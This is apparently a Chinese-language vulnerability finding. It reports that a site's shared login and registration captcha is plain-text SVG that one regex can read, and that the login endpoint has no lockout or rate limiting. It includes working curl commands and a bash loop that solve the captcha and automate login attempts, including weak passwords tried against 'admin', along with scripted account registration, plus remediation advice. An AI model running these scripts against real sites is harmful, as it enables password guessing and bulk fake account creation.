# 图形验证码明文 SVG 下发 + 登录口零锁定零限速 → 认证面可全自动程序化通过

## 0. 一句话

登录/注册共用的图形验证码接口返回**明文 SVG**：四个字符直接写成独立 `<text>` 节点，一条正则即得答案，无需 OCR；配合登录口**零失败锁定、零延迟递增、零 429**，"图形验证码"这道唯一反自动化闸门完全失效，可对任意 username 做无上限在线口令猜解。

## 1. 前置条件

- 目标站公网可达；零账号 / 零 Cookie。
- `curl --noproxy '*'` 直连（走代理会改写响应，是常见假阴性）；cookie 必须 `-b/-c` 同一 jar。
- 目标为 Express 手写站（响应头 `x-powered-by: Express`），非 Next.js —— 这条只是加速指纹，不是必要条件。

## 2. 第一步：从登录页 HTML 定位真实验证码 URL（别猜路径）

```bash
T=https://<host>
curl -sS -k --noproxy '*' "$T/user/authentication/login" -o login.html
grep -nE 'captcha|image-code' login.html
```

参考命中（Express 默认渲染）：

```html
<img src="/user/captcha/image?action=login" class="image-code" id="authCaptchaImage" alt="验证码">
<input type="text" class="form-control" name="captcha" id="image-captcha" required>
```

注册页同构：`<img src="/user/captcha/image?action=register" ...>`。

**关键旁证**：全站唯一客户端脚本（如 `/site.js`，约 1.3KB）只做复制按钮，**不含任何验证码逻辑** ⇒ 答案是纯服务端渲染，不存在前端混淆/加密。

## 3. 第二步：明文答案直读（决定性证据）

```bash
curl -sS -k --noproxy '*' -c jar.txt -D hdr.txt "$T/user/captcha/image?action=login" -o cap.svg
grep -iE 'content-type|content-length|set-cookie' hdr.txt
grep -oE '>[0-9A-Za-z]</text>' cap.svg | sed 's/[><]//g;s#/text##' | tr -d '\n'; echo
```

典型响应：

```
content-type: image/svg+xml; charset=utf-8
content-length: 1499
set-cookie: <site>_captcha_login=<32hex>; Path=/; HttpOnly; SameSite=Lax; Max-Age=300

<text x="25" y="33" transform="rotate(-6 25 33)">5</text><text x="51" y="37">4</text><text x="76" y="31">X</text><text x="100" y="33">2</text>
```

⇒ 答案 `54X2`。**字符是独立 text 节点，干扰线/旋转对读取完全无影响**。

样本（同一站多次取样全部一条正则全中）：`QLYB / A4EK / CEMG / YXE9 / KCF7 / ENPU / 3JCD / RRC5 / AKQ7 / MHUV / UAFK / SNGJ / C4RM / WWCK / GQPV / NNXD / C4UK / Z9SK / 32QZ / T4LA`（4 位，`0-9A-Za-z`）。

> 附带结论：`<site>_captcha_login` 的 cookie 值与答案**无 md5/sha256 直系关系**（4 组比对全 False）。但答案本身已明文，无需从 cookie 反推。

## 4. 第三步：三态等价性验证（证明"确实是这道闸在起作用"）

只做必要次数，四发定论（同一 cookie jar）：

```bash
# a) 正确 captcha + 错口令 → 应回落到口令判定
curl -sS -k --noproxy '*' -b jar.txt -c jar.txt -o /dev/null -D - -X POST "$T/user/authentication/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=probe0001&password=WrongPass%210001&captcha=<正确答案>'
#   → 303 location: ...&err=账号或密码错误      ← 验证码这关已过

# b) 错 captcha + 同 cookie → 图形验证码错误或已过期
# c) 空 captcha（captcha=）→ 图形验证码错误或已过期
# d) 同一 cookie + 同一正确答案连发 3 次：第 1 次通过、第 2/3 次「图形验证码错误」
```

判读：

- a 命中 `err=账号或密码错误` ⇒ 读到的答案**被服务端接受**；
- b/c 命中 `err=图形验证码错误或已过期` ⇒ 阴性对照成立，不是碰巧放行；
- d ⇒ 验证码**不可重放、不可空值绕过**，但每次重新 GET 即得新答案，程序化成本为零。

## 5. 第四步：有无锁定/限速（决定能不能升级成"在线猜解面"）

```bash
for i in $(seq 1 15); do
  ANS=$(curl -sS -k --noproxy '*' -b jar.txt -c jar.txt "$T/user/captcha/image?action=login" \
        | grep -oE '>[0-9A-Za-z]</text>' | sed 's/[><]//g;s#/text##' | tr -d '\n')
  curl -sS -k --noproxy '*' -b jar.txt -c jar.txt -o /dev/null -D - -X POST "$T/user/authentication/login" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "username=<user>&password=<pass>&captcha=$ANS" | grep -iE '^HTTP|^location|^set-cookie'
  sleep 3
done
```

判据（必须是**全阴性**才算成立）：

| 观察点 | 期望（本类缺陷） | 说明 |
|---|---|---|
| 每次响应 | 303 + `err=账号或密码错误` | 无 429、无二次人机校验 |
| `Set-Cookie` | 0 次 | 无成功登录 |
| 同一 username 连续 N 次 | 无锁定、无延迟递增 | 整轮耗时由客户端 sleep 决定 |
| 出现 429 / "请稍后再试" / 锁定 | **本结论不成立** | 该实例有反自动化 |

实测参考：15 组弱凭据（admin×{admin,123456,admin123,aishop,aishop123,password,admin888} 等）15/15 全 303「账号或密码错误」，0 次 Set-Cookie，0 次 429；同一 `admin` 连试 8 次无锁定（整轮 ~200s，节奏由我方 sleep 决定）。

## 6. 旁证：注册面同门、零门槛

```bash
curl -sS -k --noproxy '*' -c jar2.txt -o /dev/null -D - -X POST "$T/user/authentication/register" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=probe0001a&password=<pass>&captcha=<答案>'
# → 303 location: /user/account/activate + Set-Cookie: <site>_session=<...>
curl -sS -k --noproxy '*' -b jar2.txt "$T/user/wallet" | grep -oE '<span class="nav-user">[^<]*</span>'
# → 回显自建用户名 + 余额 ¥0（证明是真实服务端会话）
```

说明：注册只需 `username + password + captcha`（**无邮箱/手机/邀请码/实名**），带 session 访问 `/user/account/activate` 返回激活页（CDK 激活），不带 session 则 303 到 login ⇒ 会话真实。该验证码是登录与注册**共用的唯一反自动化闸门**。

## 7. 影响判定（不夸大）

- **成立**：反自动化控制失效。验证者可对任意 username 做无上限在线口令猜解，且能零门槛批量注册。
- **未成立**：未取得任何真实账号口令（弱凭据全阴、未投字典），因此**不写"已获取后台权限"**。

## 8. 证伪条件（任一命中即本结论不成立）

1. 同一 cookie 重复使用同一答案能通过；
2. 空 captcha 能通过；
3. 连续失败后出现 429 / 锁定 / 二次人机校验。

## 9. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 取图返回 PNG/JPG 而不是 SVG | 该站用图片验证码，本方法不适用 → 改 ddddocr 路线 |
| SVG 里文字被转成 path（`<path d=...>`） | 字形已轮廓化，需 OCR；先 `grep -c '<text' cap.svg` 确认 |
| 答案读出来了但一直"验证码错误" | cookie jar 没带上（必须 `-b/-c` 同一文件），或答案属上一次会话 |
| 登录口一直 403/419 | 可能还要 CSRF token；先从登录页 HTML 取隐藏字段 |
| 全是 429 | 该实例有限速，本条不成立，转有界弱凭据验证并停手 |
| 走代理后响应异常 | 改 `--noproxy '*'` 直连 |
| 只读到空白 | 正则要写成 `>[0-9A-Za-z]</text>`，别用 `>([^<]*)<` 漏掉多字符节点 |

## 10. 处置建议

验证码必须改为服务端持有的随机答案（图片/字体轮廓化，禁止把字符以文本节点写进 SVG）；登录口必须有按账号 + 按 IP 的双维失败计数与退避；注册同样需要独立的反自动化措施。